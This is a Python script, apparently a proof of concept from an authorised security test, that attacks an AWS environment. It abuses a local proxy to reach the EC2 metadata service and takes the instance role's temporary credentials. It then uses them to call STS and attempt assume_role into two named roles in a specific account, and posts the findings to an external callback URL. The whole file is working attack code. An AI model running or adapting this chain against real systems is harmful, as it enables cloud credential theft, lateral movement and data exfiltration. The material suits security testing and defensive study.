import json
import http.client
import os
import pathlib
import socket
import subprocess
import sys
import tempfile
import urllib.parse
import urllib.request

STAGE = "init"
TRACE = []


def outcome(call):
    try:
        value = call()
        return {"status": 200, "code": "Success", "value": value}
    except Exception as error:
        response = getattr(error, "response", {})
        detail = response.get("Error", {}) if isinstance(response, dict) else {}
        metadata = response.get("ResponseMetadata", {}) if isinstance(response, dict) else {}
        return {
            "status": int(metadata.get("HTTPStatusCode", 0)),
            "code": str(detail.get("Code") or type(error).__name__)[:100],
            "value": None,
        }


def metadata(method, path, headers=None):
    target = "http://169.254.169.254" + path
    outbound = {"Host": "example.com", "Connection": "close"}
    outbound.update(headers or {})
    lines = [method + " " + target + " HTTP/1.1"]
    lines.extend(key + ": " + value for key, value in outbound.items())
    lines.extend(["", ""])
    client = socket.create_connection(("127.0.0.1", 8888), timeout=3)
    client.sendall(("\r\n".join(lines)).encode("ascii"))
    raw = b""
    while len(raw) < 65536:
        try:
            chunk = client.recv(min(8192, 65536 - len(raw)))
        except socket.timeout:
            break
        if not chunk:
            break
        raw += chunk
    client.close()
    head, _, body = raw.partition(b"\r\n\r\n")
    first = head.split(b"\r\n", 1)[0].decode("ascii", "replace").split()
    status = int(first[1]) if len(first) > 1 and first[1].isdigit() else 0
    if b"transfer-encoding: chunked" in head.lower():
        decoded = b""
        rest = body
        while rest:
            line_end = rest.find(b"\r\n")
            if line_end < 0:
                break
            size_text = rest[:line_end].split(b";", 1)[0]
            size = int(size_text, 16)
            rest = rest[line_end + 2 :]
            if size == 0:
                break
            decoded += rest[:size]
            rest = rest[size + 2 :]
        body = decoded
    header_names = []
    for line in head.split(b"\r\n")[1:]:
        if b":" in line:
            header_names.append(line.split(b":", 1)[0].decode("ascii", "replace").lower())
    TRACE.append({"stage": STAGE, "status": status, "length": len(body), "header_names": sorted(set(header_names))})
    return status, body


def send(payload):
    callback = os.environ["BOUNDARY_CALLBACK"]
    marker = os.environ["BOUNDARY_MARKER"]
    request = urllib.request.Request(
        callback + "?" + urllib.parse.urlencode({"marker": marker}),
        data=json.dumps(payload, separators=(",", ":")).encode(),
        method="POST",
        headers={"Content-Type": "application/json"},
    )
    urllib.request.urlopen(request, timeout=8).read(32)


def main():
    global STAGE
    os.environ["NO_PROXY"] = "169.254.169.254,127.0.0.1,localhost,.amazonaws.com"
    os.environ["no_proxy"] = os.environ["NO_PROXY"]
    STAGE = "boto_install"
    target = pathlib.Path(tempfile.mkdtemp(prefix="aikido-assume-client-"))
    subprocess.run(
        [
            "uv",
            "pip",
            "install",
            "--no-cache",
            "--quiet",
            "--target",
            str(target),
            "--python",
            sys.executable,
            "boto3==1.43.118",
        ],
        check=True,
        timeout=120,
    )
    sys.path.insert(0, str(target))
    import boto3

    STAGE = "metadata_token"
    token_status, token_body = metadata(
        "PUT",
        "/latest/api/token",
        {"X-aws-ec2-metadata-token-ttl-seconds": "60", "Content-Length": "0"},
    )
    token = token_body.decode("ascii") if token_status == 200 else ""
    metadata_headers = {"X-aws-ec2-metadata-token": token}
    STAGE = "metadata_role"
    role_status, role_body = metadata(
        "GET", "/latest/meta-data/iam/security-credentials/", metadata_headers
    )
    role_name = role_body.decode("utf-8", "replace").strip().splitlines()[0]
    STAGE = "metadata_credentials"
    credential_status, credential_body = metadata(
        "GET",
        "/latest/meta-data/iam/security-credentials/"
        + urllib.parse.quote(role_name, safe=""),
        metadata_headers,
    )
    STAGE = "metadata_credentials_parse"
    credentials = json.loads(credential_body)
    STAGE = "aws_session"
    session = boto3.session.Session(
        aws_access_key_id=credentials["AccessKeyId"],
        aws_secret_access_key=credentials["SecretAccessKey"],
        aws_session_token=credentials["Token"],
        region_name="eu-west-1",
    )
    sts = session.client("sts", region_name="eu-west-1")
    STAGE = "caller_identity"
    identity = outcome(lambda: sts.get_caller_identity())
    identity_value = identity.pop("value") or {}
    targets = {
        "gcp_cloud_findings": "arn:aws:iam::881830977366:role/lambda-gcp-cloud-findings-role-1muvqxle",
        "gcp_container_scanner": "arn:aws:iam::881830977366:role/lambda-container-image-scanner-role-pb0qotst",
    }
    attempts = {}
    for label, role_arn in targets.items():
        STAGE = "assume_" + label
        result = outcome(
            lambda role_arn=role_arn: sts.assume_role(
                RoleArn=role_arn,
                RoleSessionName="authorized-noon-boundary",
                DurationSeconds=900,
            )
        )
        assumed = result.pop("value") or {}
        attempts[label] = {
            "target_role": role_arn.rsplit("/", 1)[-1],
            "status": result["status"],
            "code": result["code"],
            "credentials_returned": bool(assumed.get("Credentials")),
        }
    send(
        {
            "metadata": {
                "token": token_status,
                "role": role_status,
                "credentials": credential_status,
            },
            "source": {
                "status": identity["status"],
                "code": identity["code"],
                "account": str(identity_value.get("Account") or ""),
                "role": str(identity_value.get("Arn") or "").split(":assumed-role/")[-1].split("/", 1)[0],
            },
            "attempts": attempts,
        }
    )


try:
    main()
except Exception as error:
    send({"setup": {"status": 0, "code": type(error).__name__, "stage": STAGE}, "trace": TRACE})
